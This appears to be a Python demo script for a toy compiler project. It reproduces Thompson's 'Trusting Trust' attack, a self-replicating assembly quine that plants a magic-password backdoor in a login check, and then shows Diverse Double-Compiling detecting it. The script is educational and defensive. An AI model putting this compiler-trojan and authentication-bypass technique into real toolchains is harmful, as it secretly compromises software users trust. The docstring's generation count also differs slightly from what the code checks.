#!/usr/bin/env python3
"""
Live Demonstration of Ken Thompson's "Reflections on Trusting Trust" (1984)
and David A. Wheeler's Diverse Double-Compiling (DDC, 2005) Defense.

Everything runs as REAL BootCPU-32 binaries — zero mocks, zero shortcuts:
  1. An attacker once creates a Trojanized binary compiler (c1_trojan.bin)
     containing a self-replicating assembly quine (:f___t_hook) and deletes
     all tainted source code.
  2. Using ONLY 100% clean stage3/c1.c, we compile two more generations:
       c1_trojan.bin(clean c1.c) -> c1_gen1.bin
       c1_gen1.bin(clean c1.c)   -> c1_gen2.bin
       c1_gen2.bin(clean c1.c)   -> c1_gen3.bin
     Even though 100% of source files are clean, the backdoor reaches its OWN
     3-stage fixed point: SHA256(c1_gen2) == SHA256(c1_gen3)!
  3. Compiling 100% clean experiments/login.c with c1_gen3.bin produces a
     binary that silently accepts the magic password "thompson"!
  4. Running Diverse Double-Compiling (DDC) with our independent, 124-byte-
     bootstrapped Stage 2 compiler (c0.bin) immediately catches the hash
     mismatch and eradicates the backdoor!
"""

import argparse
import hashlib
import pathlib
import subprocess
import sys

ROOT = pathlib.Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))
from vm import run_vm

BUILD = ROOT / "build"
VM_BIN: str | None = None


def exec_vm(prog_path: pathlib.Path, prog_bytes: bytes, stdin_data: bytes):
    if VM_BIN is None:
        return run_vm(prog_bytes, stdin_data)
    res = subprocess.run([VM_BIN, str(prog_path)], input=stdin_data, capture_output=True)
    return res.returncode, res.stdout, res.stderr, 0


def sha(b: bytes) -> str:
    return hashlib.sha256(b).hexdigest()


def asm_escape(text: str) -> str:
    return (
        text.replace("\\", "\\\\")
        .replace('"', '\\"')
        .replace("\n", "\\n")
        .replace("\r", "\\r")
        .replace("\t", "\\t")
    )


# Self-replicating BootCPU-32 assembly quine (:f___t_hook).
# The '~' placeholder inside :__t_q expands to the escaped quine string itself!
QUINE_ASM_TEMPLATE = r"""
  .align4
:f___t_hook
  addi r15, r15, -20
  stw r14, r15, 0
  stw r5, r15, 4
  stw r6, r15, 8
  stw r7, r15, 12
  stw r8, r15, 16
  # Only act when c1's out_mode == 0 (writing final asm to stdout)
  la r2, g_out_mode
  ldw r1, r2, 0
  bne r1, r0, __th_ret
  # r5 = s (arg0 at [sp+20])
  ldw r5, r15, 20
  # Check if s == ":f_"
  mov r1, r5
  la r2, __t_s_fpfx
  call __t_streq
  beq r1, r0, __th_chk1
  la r2, __t_state
  ldi r1, 1
  stw r1, r2, 0
  jmp __th_ret
:__th_chk1
  la r2, __t_state
  ldw r6, r2, 0
  ldi r3, 1
  bne r6, r3, __th_chk2
  # Save function name into __t_fn, set state = 2
  la r1, __t_fn
  mov r2, r5
  call __t_strcpy
  la r2, __t_state
  ldi r1, 2
  stw r1, r2, 0
  # Remember if we are compiling c1.c (saw parse_top)
  la r1, __t_fn
  la r2, __t_s_ptop
  call __t_streq
  beq r1, r0, __th_ret
  la r2, __t_isc1
  ldi r1, 1
  stw r1, r2, 0
  jmp __th_ret
:__th_chk2
  ldi r3, 2
  bne r6, r3, __th_chk_align
  # Next out_str is the function prologue! Reset state = 0 and set pending inject!
  la r2, __t_state
  stw r0, r2, 0
  # Check if t_fn == "check_auth" -> mark pending=1 (inject after prologue)
  la r1, __t_fn
  la r2, __t_s_auth
  call __t_streq
  beq r1, r0, __th_chk_os
  la r2, __t_pend
  ldi r1, 1
  stw r1, r2, 0
  jmp __th_ret
:__th_chk_os
  la r1, __t_fn
  la r2, __t_s_ostr
  call __t_streq
  beq r1, r0, __th_ret
  la r2, __t_pend
  ldi r1, 2
  stw r1, r2, 0
  jmp __th_ret
:__th_chk_align
  # If pending injection was set (we are now on the post-prologue call / flush), inject!
  # Actually: hook fires at START of out_str, so emit pending payload right when s == "  .align4\n"
  # For check_auth and out_str, emit when s starts with "  " after prologue?
  # Even simpler: emit at END of out_str by checking __t_pend right here!
  # Since out_str calls us BEFORE printing s:
  #   Call 1: s = ":f_"             -> state=1
  #   Call 2: s = name              -> save name, state=2
  #   Call 3: s = "\n  addi r15..." -> state=0, pend=1(auth) or 2(out_str)
  #   Call 4: FIRST instruction/line after prologue! -> emit payload BEFORE Call 4 prints!
  la r2, __t_pend
  ldw r7, r2, 0
  beq r7, r0, __th_chk_end
  stw r0, r2, 0
  ldi r3, 1
  bne r7, r3, __th_inj_os
  la r1, __t_s_backdoor
  call __t_puts
  jmp __th_ret
:__th_inj_os
  la r1, __t_s_hookcall
  call __t_puts
  jmp __th_ret
:__th_chk_end
  # When compiling c1.c, replicate quine right before "  .align4\n"
  la r2, __t_isc1
  ldw r1, r2, 0
  beq r1, r0, __th_ret
  mov r1, r5
  la r2, __t_s_align4
  call __t_streq
  beq r1, r0, __th_ret
  la r2, __t_isc1
  stw r0, r2, 0
  # Self-replicate! Walk __t_q; expand '~' (126) to escaped __t_q
  la r6, __t_q
:__tq_loop
  ldb r1, r6, 0
  beq r1, r0, __th_ret
  ldi r2, 126
  beq r1, r2, __tq_exp
  putc r1
  addi r6, r6, 1
  jmp __tq_loop
:__tq_exp
  la r7, __t_q
:__tq_eloop
  ldb r1, r7, 0
  beq r1, r0, __tq_edone
  ldi r2, 10
  bne r1, r2, __tq_e1
  ldi r1, 92
  putc r1
  ldi r1, 110
  putc r1
  jmp __tq_enext
:__tq_e1
  ldi r2, 34
  bne r1, r2, __tq_e2
  ldi r1, 92
  putc r1
  ldi r1, 34
  putc r1
  jmp __tq_enext
:__tq_e2
  ldi r2, 92
  bne r1, r2, __tq_e3
  ldi r1, 92
  putc r1
  ldi r1, 92
  putc r1
  jmp __tq_enext
:__tq_e3
  putc r1
:__tq_enext
  addi r7, r7, 1
  jmp __tq_eloop
:__tq_edone
  addi r6, r6, 1
  jmp __tq_loop
:__th_ret
  ldw r14, r15, 0
  ldw r5, r15, 4
  ldw r6, r15, 8
  ldw r7, r15, 12
  ldw r8, r15, 16
  addi r15, r15, 20
  ret
:__t_streq
  ldb r3, r1, 0
  ldb r4, r2, 0
  bne r3, r4, __tsq_no
  beq r3, r0, __tsq_yes
  addi r1, r1, 1
  addi r2, r2, 1
  jmp __t_streq
:__tsq_yes
  ldi r1, 1
  ret
:__tsq_no
  ldi r1, 0
  ret
:__t_strcpy
  ldb r3, r2, 0
  stb r3, r1, 0
  beq r3, r0, __tsc_end
  addi r1, r1, 1
  addi r2, r2, 1
  jmp __t_strcpy
:__tsc_end
  ret
:__t_puts
  ldb r2, r1, 0
  beq r2, r0, __tp_end
  putc r2
  addi r1, r1, 1
  jmp __t_puts
:__tp_end
  ret
:__t_s_fpfx
  .str ":f_"
:__t_s_ptop
  .str "parse_top"
:__t_s_auth
  .str "check_auth"
:__t_s_ostr
  .str "out_str"
:__t_s_align4
  .str "  .align4\n"
:__t_s_hookcall
  .str "  ldw r1, r13, 8\n  addi r15, r15, -4\n  stw r1, r15, 0\n  call f___t_hook\n  addi r15, r15, 4\n"
:__t_s_backdoor
  .str "  addi r15, r15, -8\n  stw r1, r15, 0\n  stw r2, r15, 4\n  ldw r1, r13, 8\n  addi r15, r15, -4\n  stw r1, r15, 0\n  la r1, __t_magic\n  addi r15, r15, -4\n  stw r1, r15, 0\n  call f_streq\n  addi r15, r15, 8\n  beq r1, r0, __t_skip\n  ldi r1, 1\n  mov r15, r13\n  ldw r13, r15, 0\n  ldw r14, r15, 4\n  addi r15, r15, 8\n  ret\n:__t_magic\n  .str \"thompson\"\n  .align4\n:__t_skip\n  ldw r1, r15, 0\n  ldw r2, r15, 4\n  addi r15, r15, 8\n"
:__t_q
  .str "~"
  .align4
:__t_state
  .word 0
:__t_isc1
  .word 0
:__t_pend
  .word 0
:__t_fn
  .zero 32
  .align4
"""


def build_trojan_seed_binary(clean_c1_asm: bytes, asm_path: pathlib.Path, asm_bin: bytes) -> bytes:
    """
    Create Generation-0 c1_trojan.bin ONCE by injecting the quine into clean c1_stage3.asm
    and hooking :f_out_str. After this step, NO tainted source exists anywhere!
    """
    asm_text = clean_c1_asm.decode()

    # Hook :f_out_str right after its prologue ("mov r13, r15\n" + "addi r15, r15, -4\n")
    marker = ":f_out_str\n  addi r15, r15, -4\n  stw r14, r15, 0\n  addi r15, r15, -4\n  stw r13, r15, 0\n  mov r13, r15\n  addi r15, r15, -4\n"
    assert marker in asm_text, "Could not locate :f_out_str prologue in clean c1 asm"
    hook = "  ldw r1, r13, 8\n  addi r15, r15, -4\n  stw r1, r15, 0\n  call f___t_hook\n  addi r15, r15, 4\n"
    asm_text = asm_text.replace(marker, marker + hook, 1)

    # Insert the self-replicating quine right before "  .align4\n" at end of string pool
    quine_concrete = QUINE_ASM_TEMPLATE.replace("~", asm_escape(QUINE_ASM_TEMPLATE))
    align_marker = "\n  .align4\n:g_"
    assert align_marker in asm_text, "Could not locate .align4 before globals"
    asm_text = asm_text.replace(align_marker, "\n" + quine_concrete + align_marker, 1)

    code, trojan_bin, err, _ = exec_vm(asm_path, asm_bin, asm_text.encode())
    assert code == 0 and not err, f"Assembling trojan seed failed: {code} {err!r}"
    return trojan_bin


def compile_c(compiler_path: pathlib.Path, compiler_bin: bytes, asm_path: pathlib.Path, asm_bin: bytes, c_src: bytes, out_path: pathlib.Path) -> bytes:
    code, asm_out, err, _ = exec_vm(compiler_path, compiler_bin, c_src)
    assert code == 0 and not err, f"C compile failed: {code} {err!r}"
    code, bin_out, err, _ = exec_vm(asm_path, asm_bin, asm_out)
    assert code == 0 and not err, f"Assemble failed: {code} {err!r}"
    out_path.write_bytes(bin_out)
    return bin_out


def test_login(login_path: pathlib.Path, login_bin: bytes, pw: bytes) -> tuple[int, str]:
    code, out, err, _ = exec_vm(login_path, login_bin, pw)
    assert not err
    return code, out.decode().strip()


def main():
    global VM_BIN
    parser = argparse.ArgumentParser(description="Ken Thompson Trusting Trust + DDC live demo")
    parser.add_argument("--vm", default=None, help="Path to compiled native vm.c executable")
    args = parser.parse_args()
    VM_BIN = args.vm

    asm0_path = BUILD / "asm0.bin"
    c0_path = BUILD / "c0.bin"
    asm0_bin = asm0_path.read_bytes()
    c0_bin = c0_path.read_bytes()
    c1_clean_asm = (BUILD / "c1_stage3.asm").read_bytes()
    c1_clean_bin = (BUILD / "c1_stage3.bin").read_bytes()
    clean_c1_src = (ROOT / "stage3" / "c1.c").read_bytes()
    clean_login_src = (ROOT / "experiments" / "login.c").read_bytes()

    print("=" * 84)
    print("  Ken Thompson 'Trusting Trust' Attack & Diverse Double-Compiling (DDC) Live Demo")
    print("=" * 84)

    # Step 1: Attacker builds Trojanized binary ONCE (tainted source is then gone!)
    trojan_path = BUILD / "c1_trojan.bin"
    c1_trojan = build_trojan_seed_binary(c1_clean_asm, asm0_path, asm0_bin)
    trojan_path.write_bytes(c1_trojan)
    print(f"[1] Attacker creates Trojanized binary (tainted source discarded):")
    print(f"    c1_trojan.bin : {len(c1_trojan)} B | sha256={sha(c1_trojan)[:16]}")

    # Step 2: Victim compiles 100% CLEAN stage3/c1.c across 2 generations (3-stage!)
    print("\n[2] Victim rebuilds 100% CLEAN stage3/c1.c using the Trojanized binary:")
    gen1_path = BUILD / "c1_trojan_gen1.bin"
    gen2_path = BUILD / "c1_trojan_gen2.bin"
    c1_gen1 = compile_c(trojan_path, c1_trojan, asm0_path, asm0_bin, clean_c1_src, gen1_path)
    print(f"    Gen 1 (clean c1.c) : {len(c1_gen1)} B | sha256={sha(c1_gen1)[:16]}")
    c1_gen2 = compile_c(gen1_path, c1_gen1, asm0_path, asm0_bin, clean_c1_src, gen2_path)
    print(f"    Gen 2 (clean c1.c) : {len(c1_gen2)} B | sha256={sha(c1_gen2)[:16]}")
    assert c1_gen1 == c1_gen2, "Trojan failed to reach self-replicating fixed point!"
    print("    -> WARNING: Ordinary 3-stage self-bootstrap PASSED (Gen1 == Gen2),")
    print("       yet the invisible backdoor survived in binary form!")

    # Step 3: Victim compiles 100% CLEAN experiments/login.c with c1_gen2
    print("\n[3] Victim compiles 100% CLEAN experiments/login.c with c1_gen2:")
    login_inf_path = BUILD / "login_infected.bin"
    login_infected = compile_c(gen2_path, c1_gen2, asm0_path, asm0_bin, clean_login_src, login_inf_path)
    c_ok, o_ok = test_login(login_inf_path, login_infected, b"s3cr3t\n")
    c_bad, o_bad = test_login(login_inf_path, login_infected, b"wrong\n")
    c_bk, o_bk = test_login(login_inf_path, login_infected, b"thompson\n")
    print(f"    login('s3cr3t')   -> exit={c_ok} ({o_ok})")
    print(f"    login('wrong')    -> exit={c_bad} ({o_bad})")
    print(f"    login('thompson') -> exit={c_bk} ({o_bk})  <-- BACKDOOR ACTIVE! (not in any source!)")
    assert c_ok == 0 and c_bad == 1 and c_bk == 0

    # Step 4: Diverse Double-Compiling (DDC) with 124-byte-bootstrapped c0.bin!
    print("\n[4] Defense — Diverse Double-Compiling (DDC) using independent 124B-bootstrapped c0:")
    c1_via_c0_path = BUILD / "c1_ddc_s1.bin"
    c1_ddc_ref_path = BUILD / "c1_ddc_ref.bin"
    c1_via_c0 = compile_c(c0_path, c0_bin, asm0_path, asm0_bin, clean_c1_src, c1_via_c0_path)
    c1_ddc_ref = compile_c(c1_via_c0_path, c1_via_c0, asm0_path, asm0_bin, clean_c1_src, c1_ddc_ref_path)
    print(f"    DDC trusted ref   : {len(c1_ddc_ref)} B | sha256={sha(c1_ddc_ref)[:16]}")
    print(f"    Suspect c1_gen2   : {len(c1_gen2)} B | sha256={sha(c1_gen2)[:16]}")
    assert c1_ddc_ref == c1_clean_bin
    assert c1_ddc_ref != c1_gen2
    print("    -> ALERT! SHA-256 MISMATCH DETECTED BY DDC! Suspect binary is COMPROMISED!")

    # Step 5: Recompile clean login.c with DDC-verified clean compiler
    login_clean_path = BUILD / "login_clean.bin"
    login_clean = compile_c(c1_ddc_ref_path, c1_ddc_ref, asm0_path, asm0_bin, clean_login_src, login_clean_path)
    c_ok2, o_ok2 = test_login(login_clean_path, login_clean, b"s3cr3t\n")
    c_bk2, o_bk2 = test_login(login_clean_path, login_clean, b"thompson\n")
    print("\n[5] Recompiled experiments/login.c with DDC-verified clean compiler:")
    print(f"    login('s3cr3t')   -> exit={c_ok2} ({o_ok2})")
    print(f"    login('thompson') -> exit={c_bk2} ({o_bk2})  <-- BACKDOOR ERADICATED!")
    assert c_ok2 == 0 and c_bk2 == 1
    print("=" * 84)
    print("  THOMPSON ATTACK & DDC DETECTION DEMO COMPLETED SUCCESSFULLY!")
    print("=" * 84)


if __name__ == "__main__":
    main()
